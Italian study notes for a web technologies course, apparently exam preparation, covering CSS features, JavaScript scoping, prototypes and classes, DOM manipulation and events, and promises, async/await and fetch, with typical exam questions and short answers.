### Shorthand `flex`

Lo shorthand `flex` raccoglie tre proprietà in una: `flex: grow shrink basis`. In particolare `flex: 1` equivale a `1 1 0%`.

```css
.item { flex: 1 1 100px; }  /* equivale a flex-grow:1; flex-shrink:1; flex-basis:100px */
```

### `@supports`

La regola `@supports` applica stili solo se il browser supporta una coppia (property: valore): è la feature detection in CSS, che permette di fornire un fallback e una versione avanzata.

```css
.cards { display: block; }
@supports (display: grid) {
  .cards { display: grid; grid-template-columns: 1fr 1fr; }
}
```

### Nesting nativo con `&`

Il nesting nativo permette di annidare regole dentro le regole: `&` rappresenta il selettore genitore. Si possono annidare non solo selettori ma anche media query e costrutti interi dentro le regole.

**Domanda tipica:** Come funziona & nel nesting nativo e dentro quali costrutti si può annidare? Risposta: `&` rappresenta il selettore genitore; si possono annidare regole, media query e selettori.

```css
.card {
  background-color: lightblue;
  :is(h2, p) { font-size: 1.25em; }
}
```

```css
.card {
  background: white;
  &:hover { background: lavender; }
  & > h2 { color: rebeccapurple; }
}
```

### Immagini responsive: `srcset`, `<picture>`, `sizes`

Per servire immagini adaptive si usano tre strumenti complementari. `srcset` offre più risoluzioni della stessa immagine per DPR e larghezza, e il browser sceglie quella giusta. `<picture>` con `<source media=...>` serve per l'arte direction: cambiare davvero l'immagine (o il ritaglio) in base alle condizioni. `sizes` dichiara la larghezza a cui l'immagine sarà resa, così il browser può scegliere la risorsa corretta tra le offerte di `srcset`.

**Domanda tipica:** Quando si usa srcset, quando <picture> e a cosa serve sizes? Risposta: `srcset` offre risoluzioni della stessa immagine per DPR/larghezza; `<picture>` cambia l'arte (arte direction); `sizes` dichiara la larghezza resa.

```html
<img src="fu-tzu-400.jpg"
     srcset="fu-tzu-400.jpg 400w, fu-tzu-800.jpg 800w, fu-tzu-1200.jpg 1200w"
     alt="Portrait of the great master Fu-Tzu">
```

```html
<picture>
  <source media="(max-width: 200px)" srcset="fu-tzu-400.png">
  <source media="(max-width: 400px)" srcset="fu-tzu-800.png">
  <img src="fu-tzu-1200.png" alt="Portrait of the great master Fu-Tzu">
</picture>
```

### Media query su preferenze utente

Le media query possono rispondere anche alle preferenze di accessibilità e ambiente dell'utente: `prefers-color-scheme` per il tema chiaro/scuro, `prefers-reduced-motion` per chi preferisce meno animazioni, `prefers-contrast` e `forced-colors` per alti contrasti e colori di sistema. Offrire stili alternativi alle preferenze di sistema è parte dell'accessibilità.

**Domanda tipica:** Che cosa fanno prefers-color-scheme e prefers-reduced-motion e perché contano per l'accessibilità? Risposta: permettono di offrire temi/animazioni alternativi alle preferenze di sistema dell'utente.

```css
:root { --bg-color: white; --text-color: indigo; }
@media (prefers-color-scheme: dark) {
  :root { --bg-color: indigo; --text-color: white; }
}
```

## Lezione 8 — JavaScript

### Inserire JavaScript in una pagina

Il JavaScript entra nella pagina con un tag `<script>`: o con il codice inline tra le tag, oppure con `src` che punta a un file esterno.

```html
<script> console.log("Hello World!"); </script>
<script src="script.js"></script>
```

### `var` vs `let` vs `const`

Le tre parole chiave dichiarano variabili con semantica diversa. `var` è function-scoped e hoisted: prima dell'assegnazione vale `undefined`, e si può leggere senza errore. `let` e `const` sono block-scoped e non sono inizializzate: fino a quando non esegue la dichiarazione si trovano nella TDZ (temporal dead zone) e leggerle produce un ReferenceError. `const` rende il binding non riassegnabile, ma gli oggetti dichiarati con `const` restano mutabili.

```javascript
let bool;
bool = true;
if (bool) {
    let msg = "Hello"; // visibile solo dentro il blocco
    console.log(msg);
}
```

```javascript
{
    console.log(x); // ReferenceError: can't access 'x' before initialization
    let x = 1;
}
```

```javascript
if (true) {
    console.log(n); // undefined (non errore!)
    var n = 1;
}
console.log(n); // 1
```

**Domanda tipica:** Spiega TDZ, hoisting e la differenza tra `var`, `let` e `const`; cosa succede se leggi una `let` prima della sua dichiarazione? Risposta: verifica la comprensione dello scope e del ciclo di vita dei binding: `var` è hoisted a `undefined`, `let`/`const` sono in TDZ e leggerle prima della dichiarazione lancia un ReferenceError.

### `this`

Il valore di `this` non dipende da dove la funzione è scritta ma da COME viene chiamata. Come metodo di un oggetto, `this` è l'oggetto; come chiamata libera, `this` è `undefined` in strict mode (o `window` in sloppy); con `new`, `this` è la nuova istanza; nelle arrow function non c'è `this` proprio ma quello lessicale del contesto di definizione.

**Domanda tipica:** Spiega come cambia il valore di this nei quattro modi di chiamata: metodo, chiamata libera, new, arrow function. Risposta: `this` è determined dalla modalità di chiamata, non da dove la funzione è scritta: metodo → oggetto; chiamata libera → `undefined`/`window`; `new` → nuova istanza; arrow → `this` lessicale.

```javascript
let john = { name: "John", greet() { console.log(`Hi, I'm ${this.name}!`); } };
```

```javascript
function Pet(name, species) {
    this.name = name;
    this.species = species;
}
let rick = new Pet("Richard", "Lizard");
```

### Arrow function

Le arrow function non hanno proprio `this`, né `arguments`, né si possono usare come costruttori con `new`: ereditano il `this` lessicale del contesto in cui sono definite. Sono ideali per callback e per metodi di oggetto che devono vedere il `this` esterno.

**Domanda tipica:** Perché una arrow function non ha il proprio this/arguments e quando non conviene usarla? Risposta: eredita il this lessicale; non va usata come metodo di oggetto né come costruttore.

### Closure

Una closure è una funzione che ricorda l'ambiente lessicale in cui è stata creata: anche dopo che la funzione esterna è ritornata, le variabili catturate restano vive. È il meccanismo utile per stato privato, counter e factory.

```javascript
function getGreeter(message) {
    let sep = ",";
    return function(name) {
        console.log(`${message}${sep} ${name}!`);
    }
}
let helloGreeter = getGreeter("Hello"); // "cattura" message e sep
```

**Domanda tipica:** Cos'è una closure e perché il loop `for` con `var` e con `let` si comporta diversamente nelle callback? Risposta: `let` crea un binding per iterazione, quindi ogni callback vede il suo valore; `var` condivide lo stesso binding, quindi tutte le callback vedono l'ultimo valore.

### Oggetti: copia, shallow e deep

Assegnare un oggetto a un'altra variabile copia la referenza: entrambe le variabili puntano allo stesso oggetto. Una shallow copy (`{...obj}` o `Object.assign`) copia i valori delle proprietà, ma le proprietà che sono oggetti restano condivise tra originale e copia. Per duplicare davvero ricorsivamente serve una deep copy, con ricorsione manuale o con `structuredClone`.

**Domanda tipica:** Che differenza c'è tra assegnamento, shallow copy e deep copy; quando basta {...obj}? Risposta: la shallow copy condivide le proprietà oggetto annidate; il deep copy duplica ricorsivamente. `{...obj}` basta solo se non ci sono oggetti annidati da clonare.

```javascript
function clone(object) {
    let copy = {};
    for (let key in object) {
        copy[key] = (typeof object[key] === "object") ? clone(object[key]) : object[key];
    }
    return copy;
}
```

### Optional chaining `?.`

L'optional chaining interrompe la valutazione della catena se un intermedio è `null` o `undefined`, restituendo `undefined` invece di lanciare un TypeError. Si combina con `??` per fornire un default quando il risultato è `undefined`.

**Domanda tipica:** Cosa restituisce a?.b?.c se a è null e come si combina con ?? per un default? Risposta: `?.` interrompe la catena su null/undefined restituendo `undefined`; `??` fornisce il default.

### Strict mode

Con `'use strict'` il JavaScript diventa più severo: le assegnazioni implicite a globali producono errore, il `this` non viene coercito (resta `undefined` invece di diventare `window`), e i nomi duplicati sono vietati.

```javascript
"use strict";
/* JavaScript code here */
```

### `==` vs `===`

`==` applica la coercion prima di confrontare (per esempio `'1'==1` è true); `===` confronta tipo e valore senza coercione. Meglio preferire sempre `===`.

### Function declarations vs expressions

Le function declarations sono hoisted e si possono chiamare prima della loro definizione; le function expressions (e le arrow) no, perché il binding va prima assegnato.

```javascript
function greet(name, message = "Hello") {
    console.log(`${message} ${name}`);
}
```

```javascript
let greet = function(name) { console.log(`Hello ${name}!`); };
let salute = (name) => { console.log(`Howdy ${name}!`); };
```

### Flag e descriptor delle proprietà

Ogni proprietà ha flag di controllo: `writable` (se è riscrivibile), `enumerable` (se compare nelle iterazioni) e `configurable` (se si può cancellare o ridichiarare). Si controllano con `Object.defineProperty`.

### Getter e setter

Con `get prop()` e `set prop(v)` si mette una logica dietro una proprietà: si legge come una proprietà normale ma il codice può calcolare o trasformare il valore.

```javascript
let p = {
    first: "John", last: "Smith",
    get fullName() { return `${this.first} ${this.last}`; },
    set fullName(name) { [this.first, this.last] = name.split(" "); }
};
p.fullName; // si accede come proprietà, senza ()
```

### Scope

Gli scope sono tre livelli: globale, di funzione e di blocco. La catena di scope risolve i nomi dal più interno al più esterno: una funzione cerca prima nel proprio scope, poi in quello genitore, e così via fino al globale.

### Array: `length` e mutabilità

La proprietà `length` di un array è scrivibile: abbassarla tronca l'array, alzarla lo estende con buchi. `push/pop/shift/unshift` mutano l'array. Gli indici degli array sono in realtà stringhe numeriche.

### Metodi array

Gli metodi principali sono `map/filter/reduce/find/some/every/forEach/slice/splice`. Attenzione alla mutabilità: `map/filter/slice` non mutano l'array originale, `splice` sì.

### Iterazione

`for...of` itera sugli elementi degli iterabili (array, stringhe, map, set); `for...in` itera sulle chiavi enumerable ed è da evitare sugli array, perché include anche chiavi ereditate e non è ordinato come ci si aspetta.

### Destructuring e rest

Il destructuring estrae valori in un'unica espressione: `const {a, b} = obj` per gli oggetti, `const [x, ...rest] = arr` per gli array, dove il rest raccoglie gli elementi restantes.

## Lezione 9 — Prototipi, Classi, Errori, Moduli

### Ereditarietà prototipale

In JavaScript ogni oggetto ha un prototipo, il link interno `[[Prototype]]`. Quando si cerca una proprietà che non si trova sull'oggetto, la ricerca sale la catena dei prototipi fino a trovare la proprietà o fino alla fine. Si può ispezionare la catena con `Object.getPrototypeOf` e modificarla con `Object.setPrototypeOf`.

```js
let pet = { legs: 4 };
let cat = { name: "Garfield" };
Object.setPrototypeOf(cat, pet);
cat.legs;      // 4 (dalla catena)
snake.legs = 0; // snake ora ha una proprietà propria legs
```

**Domanda tipica:** Descrivi la catena prototipale di `arr.push()` e cosa succede se manca una proprietà nella catena. Risposta: è il meccanismo di delega alla base di metodi built-in e di `extends`: se la proprietà non si trova in nessun anello della catena, il risultato è `undefined` (o un errore se si chiama un metodo inesistente).

### `instanceof`

L'operatore `instanceof` verifica se il prototipo di una classe compare nella catena prototipale dell'oggetto; funziona anche con classi ES6.

**Domanda tipica:** Come funziona instanceof e perché può fallire tra contesti (es. iframe) diversi? Risposta: cammina la catena prototipale confrontando per identità di riferimento; oggetti di realm diversi (es. iframe) non condividono i prototipi, quindi il test fallisce anche se le forme sono identiche.

```js
pet instanceof Pet;    // true
pet instanceof Object; // true
```

### Costruttori e `new`

La parola chiave `new` esegue quattro passi: crea un nuovo oggetto, ne imposta `[[Prototype]]` al prototipo del costruttore, esegue il corpo del costruttore con `this` uguale al nuovo oggetto, e lo restituisce (a meno che il corpo non restituisca esplicitamente un altro oggetto).

**Domanda tipica:** Elenca i passi che esegue new Costruttore(). Risposta: crea oggetto, imposta `[[Prototype]]` a `Costruttore.prototype`, esegue il corpo con `this` = nuovo oggetto, lo restituisce (se non restituisce altro).

### `prototype` vs `[[Prototype]]`

C'è una distinzione spesso interrogata: `F.prototype` è l'oggetto che `new F` metterà come prototipo degli oggetti creati, mentre `[[Prototype]]` è il link reale che ogni oggetto istanza ha nella catena. Il primo è una proprietà del costruttore, il secondo è il meccanismo di delega di ogni oggetto.

**Domanda tipica:** Differenza tra F.prototype e obj.[[Prototype]]: chi li legge e quando? Risposta: `F.prototype` è il prototipo che `new` metterà agli oggetti; `[[Prototype]]` è il link reale di ogni oggetto nella catena.

```js
function Duck(name) { this.name = name; }
Duck.prototype = { eats: true };
let chuck = new Duck("Chuck");
chuck.eats; // true, via prototype
```

### Classi ES6

Le classi sono sugar sopra i prototipi: hanno `constructor`, metodi, membri `static`, getter/setter. Con `extends` si crea una sottoclasse e `super()` chiama il costruttore del padre. In termini prototipali, `extends` imposta la catena prototipale e i metodi finiscono su `Class.prototype`, condivisi tra tutte le istanze.

**Domanda tipica:** Cosa succede con extends e super() in termini prototipali, e dove finiscono i metodi di una classe? Risposta: `extends` imposta la catena prototipale; i metodi finiscono su `Class.prototype`, condivisi tra le istanze.

```js
class Pet {
    constructor(name) { this.name = name; }
    greet() { /* ... */ }
}
let pet = new Pet("Chuck");
```

```js
class Duck {
    species = "Duck";           // proprietà
    get fullDescription() { return `${this.name} the ${this.species}`; }
}
```

```js
class Duck extends Pet {
    greet() { console.log("Quack!"); } // override
}
```

### Metodi su `this` vs sul prototype

Un metodo definito dentro il `constructor` è per istanza (ogni oggetto ne ha una copia propria); un metodo assegnato su `Class.prototype` è condiviso da tutte le istanze.

```js
Pet.prototype.describe = describe; // metodo condiviso sul prototype
```

### Array come oggetti

Gli array sono oggetti con indici: si può assegnare a un indice lontano e la `length` si adatta, e si può troncare abbassando la `length`. Per un test affidabile che qualcosa sia un array si usa `Array.isArray`. Il destructuring con rest funziona anche sugli array.

```js
let a = [1, 2, 3];
a[999] = 998;   // a.length diventa 1000
a.length = 3;   // tronca l'array
```

```js
let [a, b, ...rest] = [1, 2, 3, 4, 5]; // rest = [3, 4, 5]
```

Un oggetto diventa iterabile definendo il metodo `[Symbol.iterator]`, che restituisce un iteratore con `next()`:

```js
range[Symbol.iterator] = function() {
    return { current: this.min, max: this.max, step: this.step,
        next() {
            let n = { done: false, value: this.current };
            if (n.value > this.max) n.done = true;
            this.current += this.step;
            return n;
        } };
};
```

### Map vs Object e Set

Una `Map` accetta chiavi di qualsiasi tipo, mantiene l'ordine di inserimento e ha una proprietà `size`; un Object plain ha chiavi solo string o symbol e un ordine meno garantito. Un `Set` è una collezione di valori unici con `add/has/delete/size`, utile per deduplicare.

### try/catch/finally

Il blocco `try` racchiude il codice che può lanciare, `catch(err)` cattura l'errore, e `finally` esegue sempre, anche dopo un `return`. `throw` può sollevare qualsiasi valore, non solo oggetti Error.

**Domanda tipica:** Quando esegue finally e quali valori può lanciare throw? Risposta: `finally` esegue sempre, anche dopo un return; `throw` può sollevare qualsiasi valore, non solo Error.

```js
try {
    x = 1; // errore
} catch (error) {
    console.log(error.name, error.message);
} finally {
    console.log("done");
}
```

### Errori custom

Si possono creare errori personalizzati estendendo `Error` con `name` e `message` propri, e lanciarli con `throw new MiError(...)`.

```js
class MyError extends Error {
    constructor(message = "Whoops") { super(message); this.name = "MyError"; }
}
```

### Moduli ES

I moduli ES si compongono con `export`/`import`. Le esportazioni named permettono il tree-shaking (il bundler rimuove ciò che non è usato); l'esportazione default è una sola per modulo. L'import dinamico `import()` carica un modulo a runtime, ed è lo strumento del lazy load.

**Domanda tipica:** Differenza tra export named e default e quando conviene il import() dinamico? Risposta: i named permettono tree-shaking; il default è uno per modulo; `import()` carica a runtime per lazy load.

```js
// pet-module.js
export function Pet(name, age) { this.name = name; this.age = age; }
let msg = "Hello"; // privato, non esportato

// script-module.js
import { Pet, greet as greetPet } from './pet-module.js';
```

## Lezione 10 — JavaScript in a Browser Environment

### Gli ambiti del browser

In una pagina il JavaScript vive in tre ambiti: l'oggetto globale `window` (che porta timer, location e tutto il globale), il DOM (l'albero degli elementi) e il BOM (Browser Object Model: navigator, screen, history, location). Le funzioni dichiarate in alto livello diventano proprietà di `window`, e possono essere chiamate sia come funzioni sia come proprietà.

```js
let msg = "Hello";
function greet(name) { console.log(`${msg}, ${name}!`); }

greet("Web Technologies");     // richiamata come funzione globale
window.greet("window object"); // la stessa funzione, come proprietà di window
```

### Selezione: `querySelector(All)` vs `getElementsBy*`

`querySelector` accetta qualsiasi selettore CSS e restituisce il primo nodo che corrisponde; `querySelectorAll` restituisce un array statico di tutti i corrispondenti. I metodi `getElementsByClassName`/`getElementsByTagName` restituiscono invece HTMLCollection live: si aggiornano da soli quando il DOM cambia. `querySelectorAll` può essere chiamato anche su un sottoalbero (es. `sidebar.querySelectorAll`), limitando la ricerca a quel sottoalbero.

```js
document.getElementById("a");            // elemento per attributo id
document.getElementsByClassName("foo");  // HTMLCollection
document.getElementsByName("c");        // NodeList
document.querySelector("ul > li");       // primo <li> che corrisponde
document.querySelectorAll("ul > li");    // tutti i <li> che corrispondono
```

```js
let links = document.getElementsByTagName("a"); // HTMLCollection (1)
// ...il documento viene esteso con altri <a>...
console.log(links); // HTMLCollection (3): la collezione si è aggiornata da sola
```

```js
let sidebar = document.querySelector(".sidebar");
let links = sidebar.querySelectorAll("a"); // cerca solo dentro sidebar
```

**Domanda tipica:** Confronta `querySelectorAll` e `getElementsByClassName` in termini di selettori, tipo di ritorno e live vs static. Risposta: la live collection si aggiorna da sola al mutate del DOM, l'array statico no.

### `children` vs `childNodes`

`childNodes` contiene tutti i nodi figli, inclusi i nodi text (gli spazi tra i tag) e i comment; `children` contiene solo gli elementi Element. Analogamente, `firstChild` può essere un nodo text mentre `firstElementChild` è il primo elemento.

**Domanda tipica:** Differenza tra children e childNodes e tra firstChild e firstElementChild? Risposta: `childNodes` include nodi text (gli spazi tra i tag) e comment; `children` solo elementi Element.

```html
<main><h1>Hello DOM!</h1><!-- comment --><p>DOM is <em>FUN</em>!</p></main>
<script>
  document.querySelector("main").childNodes; // [#text, h1, #text, #comment, #text, p, #text]
  document.querySelector("main").children;   // HTMLCollection { h1, p }
</script>
```

### Gerarchia classi dei nodi

La gerarchia dei nodi è `EventTarget` → `Node` → `Document`/`Element`/`CharacterData`. `EventTarget` dà `addEventListener`; `Node` la traversata dell'albero; `Element` i metodi di selettura e creazione; `Document` è la root del documento.

**Domanda tipica:** Descrivi la gerarchia EventTarget → Node → Element e cosa aggiungono Document ed Element. Risposta: `EventTarget` dà addEventListener; `Node` la traversata dell'albero; `Element` selettura/creazione; `Document` la root.

### `nodeName` vs `tagName`

Su un elemento `tagName` è il tag in maiuscolo; su un nodo text `nodeName` è `#text`; su un comment è `#comment`; sul documento è `#document`. Un nodo text non ha `tagName` (è `undefined`).

```js
let body = document.body;
body.firstChild.nodeName;         // "#text"
body.firstChild.tagName;          // undefined (non è un elemento)
body.childNodes[3].nodeName;      // "#comment"
body.firstElementChild.tagName;   // "H1"
```

### Attributi come proprietà

Gli attributi HTML sono accessibili come proprietà standard (`el.id`) o con `getAttribute`/`setAttribute`; gli attributi non standard (es. `custom`) non hanno proprietà riflessa e si leggono solo con `getAttribute`. Le proprietà riflettono lo stato, gli attributi il markup: scrivere `i.id = "w"` aggiorna sia la proprietà sia l'attributo.

```js
// <input id="x" class="inp ok" name="field" custom="y">
let i = document.body.firstElementChild;
i.id;                     // "x", attributo standard
i.classList;               // DOMTokenList ["inp", "ok"]
i.custom;                  // undefined, non è un attributo standard
i.getAttribute("custom");  // "y"
```

```js
i.id = "w";
i.classList.remove("ok"); i.classList.add("err");
i.setAttribute("custom", "k");
i.removeAttribute("name");
// → <input id="w" class="inp err" custom="k">
```

### `innerHTML` e `outerHTML`

`innerHTML` sostituisce il contenuto HTML di un elemento (attenzione al rischio XSS se il valore viene da input utente); `outerHTML` include l'elemento stesso con le sue tag.

```js
let h1 = document.querySelector("h1"); // <h1 id="h">Hello <em>DOM!</em></h1>
h1.innerHTML; // "Hello <em>DOM!</em>"
h1.outerHTML; // "<h1 id=\"h\">Hello <em>DOM!</em></h1>"

h1.innerHTML = "DOM: <em>Wow!</em>";      // nuovo contenuto dell'elemento
h1.outerHTML = `<p>${h1.innerHTML}</p>`;  // l'<h1> diventa un <p>, stesso contenuto
```

### Metodi di inserimento DOM

Per costruire l'albero si usano `appendChild`, `append`, `prepend`, `insertBefore`, `replaceChild`, `remove`, e `cloneNode(deep)` per clonare (con o senza discendenti). Gli elementi creati con `createElement` non sono nel DOM finché non li si inserisce.

```js
let heading = document.createElement("h1");  // nuovo <h1>, non ancora nel DOM
let title = document.createTextNode("Wow!"); // nuovo #text, non ancora nel DOM
heading.append(title);          // #text come figlio dell'<h1>
document.body.prepend(heading); // <h1> (con il suo figlio) in cima al <body>
```

### Dialoghi nativi

Il browser offre tre dialoghi che bloccano il thread: `alert` (mostra un OK), `confirm` (restituisce un booleano) e `prompt` (restituisce una stringa).

```js
alert("This page will ask for your input");
if (confirm("Do you want to continue?") === true) {
  let name = prompt("State your name:");
} else {
  console.log("user cancelled");
}
```

### Bubbling e capturing

La propagazione di un evento ha tre fasi: parte dal window, scende fino al target (capturing), poi risale (bubbling). Un handler si attiva nella fase giusta a seconda del terzo parametro di `addEventListener` (`true` per il capturing). Con handler in attributo, un click su un elemento profondamente annidato produce l'output in ordine dal target verso l'alto.

```html
<section onclick="console.log('section');">
  <article onclick="console.log('article');">
    <p onclick="console.log('p');">Bubbling</p>
  </article>
</section>
<!-- output in console dopo un click su <p>: p, article, section, document -->
```

**Domanda tipica:** Descrivi le tre fasi di propagazione di un evento e l'effetto del terzo parametro di `addEventListener`. Risposta: determina se l'handler si attiva in capturing o bubbling.

### Delega degli eventi

La delega consiste in un solo handler sul genitore che filtra `event.target`: così gestisce gli eventi dei figli presenti e futuri, perché gli elementi aggiunti dinamicamente ereditano il comportamento dal genitore via bubbling.

**Domanda tipica:** Che cos'è la delega degli eventi e perché gestisce anche elementi aggiunti dinamicamente? Risposta: un handler sul genitore cattura per bubbling gli eventi dei figli, presenti o futuri.

```html
<table onclick="handler(event);"><!-- ...righe con celle <td>... --></table>
<script>
  function handler(event){
    if (event.target.nodeName === "TD") {  // gestisce solo le celle
      let oldValue = parseInt(event.target.innerHTML);
      event.target.innerHTML = ++oldValue;
    }
  }
</script>
```

### `this` negli handler e oggetto evento

Negli handler tradizionali `this` vale l'elemento a cui l'handler è legato (cioè `event.currentTarget`), mentre `event.target` è l'elemento da cui l'evento è partito. L'oggetto evento porta anche `type` e `detail`. Assegnare `input.onclick` sovrascrive l'handler da attributo; `addEventListener` aggiunge invece una nuova funzione.

**Domanda tipica:** Negli handler tradizionali cosa vale this e qual è la differenza tra event.target ed event.currentTarget? Risposta: `this` = l'elemento a cui è legato l'handler (= `currentTarget`); `target` è l'elemento da cui l'evento è partito.

```html
<input type="button" value="Click me" onclick="handleClick();">
```

```js
input.onclick = () => console.log("Tap");     // sovrascrive l'handler da attributo
input.addEventListener("click", handleClick); // aggiunge una nuova funzione handler
```

```js
function handleClick(){ console.log(this.outerHTML); }
// assegnato all'<input>: stampa l'<input>; assegnato al <p>: stampa il <p>
```

```js
function handler(event){ console.log(`You pressed ${event.key}`); }
document.querySelector("input").addEventListener("keyup", handler);
```

### `stopPropagation` vs `preventDefault`

I tre metodi di controllo hanno effetti diversi: `stopPropagation` ferma la propagazione dell'evento agli ancestors; `preventDefault` ferma il comportamento di default (es. il submit di un form); `stopImmediatePropagation` ferma anche gli altri handler sullo stesso elemento.

**Domanda tipica:** Differenza tra stopPropagation, preventDefault e stopImmediatePropagation? Risposta: il primo ferma la propagazione, il secondo il comportamento di default, il terzo anche gli altri handler sullo stesso elemento.

```js
function handler(event){
  console.log(this.tagName);
  event.stopPropagation();
}
```

### Dispatching e `isTrusted`

Con `dispatchEvent` si può inviare un evento sintetico a un elemento. La proprietà `isTrusted` distingue gli eventi reali da quelli sintetici: è `true` solo per eventi generati dal browser (es. un click reale), `false` per quelli generati via JS.

**Domanda tipica:** A cosa serve dispatchEvent e come fa isTrusted a distinguere eventi reali da sintetici? Risposta: `dispatchEvent` inietta eventi programmatici; `isTrusted` è true solo per eventi generati dal browser (es. click reale).

```js
let click = new Event("click");
input.dispatchEvent(click); // isTrusted === false per gli eventi generati via JS
```

### Tabella eventi chiave

Gli eventi chiave da ricordare sono: click, dblclick, mouseover/mouseout, keydown/keyup, input, change, submit, load e DOMContentLoaded.

### `defer` vs `async`

Entrambi attributi caricano lo script in parallelo al parsing, ma differiscono nell'esecuzione: `defer` esegue dopo il parsing e nell'ordine in cui gli script appaiono; `async` esegue appena lo script è pronto, fuori ordine; senza attributi lo script blocca il parsing. Con `DOMContentLoaded` si safely accede al body quando esiste già.

**Domanda tipica:** Confronta defer, async e script senza attributi in ordine di esecuzione e rispetto al parsing. Risposta: senza attributi blocca il parsing; `defer` esegue dopo il parsing in ordine; `async` appena pronto, fuori ordine.

```js
document.addEventListener("DOMContentLoaded", () => {
  let h1 = document.body.querySelector("h1"); // ora il body esiste
  console.log(h1.innerHTML);
});
```

### Single-threaded e asincronismo

JavaScript è single-threaded: ha un solo thread di esecuzione, e un'operazione bloccante ferma tutto. L'asincronismo (timer, eventi, fetch) è delegato al browser, che completa le operazioni e le mette in coda quando il thread è libero.

**Domanda tipica:** Perché il JS è single-threaded e come fa il browser a gestire asincronismo senza bloccare? Risposta: un solo thread di esecuzione; le operazioni asincrone (timer, eventi, fetch) sono delegate al browser e completate in coda.

### Callback hell, XMLHttpRequest, corpo della Response, IndexedDB

Annidare molte callback (callback hell) rende il codice illeggibile; il problema è risolto da Promise e async/await. `XMLHttpRequest` è l'API storica asincrona (`open/send/onload`), supersedata da `fetch`. Il corpo di una Response si consuma una sola volta: i metodi `json/text/blob` lo leggono, e per rileggerlo serve `clone()`. Infine, IndexedDB è il database NoSQL del browser, per grandi quantità di dati strutturati, con API asincrona.

## Lezione 11 — Asincronismo e Rete

### Asincronismo e event loop

Il motore di JavaScript esegue due code: lo stack (le chiamate sincrona) e la code (le callback asincrone). Le operazioni asincrone — timer, eventi, fetch — non bloccano lo stack: vengono accodate ed eseguite solo quando lo stack è vuoto. È per questo che un `setTimeout` con 2000 ms non ferma il resto del codice.

```js
console.log("A");
setTimeout(() => { console.log("B"); }, 2000); // dopo 2000 ms
console.log("C"); // l'output è "A", "C" e infine "B"
```

Annidare operazioni asincrone una dentro l'altra produce la piramide nota come callback hell:

```js
firstOperation(result, (r1) => {
  secondOperation(r1, (r2) => {
    thirdOperation(r2, (r3) => { console.log(r3); });
  });
});
```

### Microtask vs task

Esistono due code di priorità: le microtask (callback delle promise, `queueMicrotask`) hanno la priorità sui task (timer, eventi I/O). Dopo ogni operazione sincrona, il motore svuota prima la coda delle microtask, poi prende un singolo task.

### Promise: ciclo di vita

Una Promise nasce `pending` e può passare a `fulfilled` o `rejected`: la transizione è irrevocabile. Il metodo `then` non esegue subito la callback, la registra: sarà eseguita in coda (microtask) quando la promise si settle, anche se è già risolta.

> ```mermaid
> flowchart LR
>   P["pending"] -->|resolve| F["fulfilled"]
>   P -->|reject| R["rejected"]
> ```

Il modello produttore/consumatore separa chi crea la promise da chi la consuma:

```mermaid
flowchart LR
  P["Codice produttore"] --> PM["Promise"] --> C["Codice consumatore"]
```

Il codice produttore vive nell'executor, la funzione che `new Promise` esegue subito:

```js
let promise = new Promise(function(resolve, reject) {
  // executor: qui il codice produttore
});
```

Prima che venga risolta, una promise è ancora `pending`:

```js
console.log(promise); // Promise { <state>: "pending" }
```

**Domanda tipica:** Descrivi il ciclo di vita di una Promise e cosa succede se chiami `then` dopo che è già risolta. Risposta: le callback vengono eseguite comunque in coda (microtask), anche se la promise è già settle.

### `then`/`catch`/`finally`

`then` riceve il valore della promise, `catch` riceve il motivo del reject, `finally` esegue sempre e non riceve valori. Tutti e tre restituiscono sempre una nuova Promise, ed è questo che rende possibile il chaining.

```js
promise.then(
  (result) => { /* Promise mantenuta */ },
  (error) => { /* Promise rifiutata */ }
);
```

```js
promise.catch((error) => { /* Promise rifiutata */ });
```

**Domanda tipica:** Cosa restituiscono then/catch/finally e perché finally non riceve il valore? Risposta: restituiscono sempre una nuova Promise (per il chaining); finally esegue sempre e ignora valore/motivo.

### Chaining

Ogni `then` restituisce una promise, e i valori restituiti dalle callback "appiattiscono" la catena: il valore restituito da un `then` diventa il valore della promise successiva. Le catene propagano gli errori fino al primo `catch`: un `throw` dentro un gestore equivale a un reject.

> ```js
> // con risultato originale 1: stampa 1, 1, 1
> promise.then((r) => { console.log(r); return r * 2; });
> promise.then((r) => { console.log(r); return r * 2; });
> ```

> ```mermaid
> flowchart TD
>   P["new Promise(executor)"] --> T1[".then()"] --> T2[".then()"] --> T3[".then()"]
> ```

Con il chaining vero, ogni `then` riceve il valore restituito dal precedente:

```js
promise
  .then((r) => { console.log(r); return r * 2; }) // 1
  .then((r) => { console.log(r); return r * 2; }) // 2
  .then((r) => { console.log(r); return r * 2; }); // 4
```

**Domanda tipica:** Perché ogni then restituisce una nuova Promise e come viaggiano gli errori in una catena? Risposta: ogni gestore produce una promise col valore restituito; un throw equivale a reject e propaga fino al primo catch.

### Metodi statici

Le promise hanno quattro metodi statici di composizione: `Promise.all` (risolve quando tutte risolvono, rejecta al primo errore), `allSettled` (aspetta tutte, non rejecta mai), `race` (si ferma alla prima che si settle, qualsiasi esito) e `any` (si ferma alla prima che risolva). Esistono anche `resolve` e `reject` per creare promise già settle.

```js
Promise.all([
  new Promise(res => setTimeout(() => res(3), 3000)),
  new Promise(res => setTimeout(() => res(2), 2000)),
  new Promise(res => setTimeout(() => res(1), 1000)),
]).then((result) => console.log(result)); // [3, 2, 1]
```

**Domanda tipica:** Confronta Promise.all, allSettled, race e any in caso di reject. Risposta: all rejecta al primo errore; allSettled non rejecta mai; race si ferma alla prima settle; any alla prima resolve.

### `async/await`

`async/await` è sugar sulle Promise. Dentro una funzione `async`, `await` sospende l'esecuzione fino al settle della promise; la funzione restituisce sempre una Promise, anche se si ritorna un valore semplice. Gli errori si gestiscono con `try/catch` attorno all'`await`.

```js
async function g() {
  return 1; // equivale a restituire Promise.resolve(1)
}
```

```js
async function f() {
  let promise = new Promise((res) => setTimeout(() => res("Done"), 2000));
  let result = await promise; // l'esecuzione si mette in pausa qui
  return result;
}
```

**Domanda tipica:** Cosa succede a await dentro una funzione async e come si gestiscono i suoi errori? Risposta: await sospende la funzione fino al settle; la funzione restituisce sempre una Promise; gli errori si gestiscono con try/catch.

### `fetch`

`fetch` restituisce una Promise verso la Response e accetta opzioni method/headers/body. Attenzione: non rejecta su 404/500 — rejecta solo su errori di rete — quindi per verificare l'esito HTTP bisogna controllare `response.ok` (o `status`).

```js
let promise = fetch("url", [options]);
```

**Domanda tipica:** Perché fetch non rejecta su 404/500 e come si verifica l'esito della richiesta? Risposta: reject solo su errori di rete; per gli errori HTTP controllare response.ok / status.

### Response

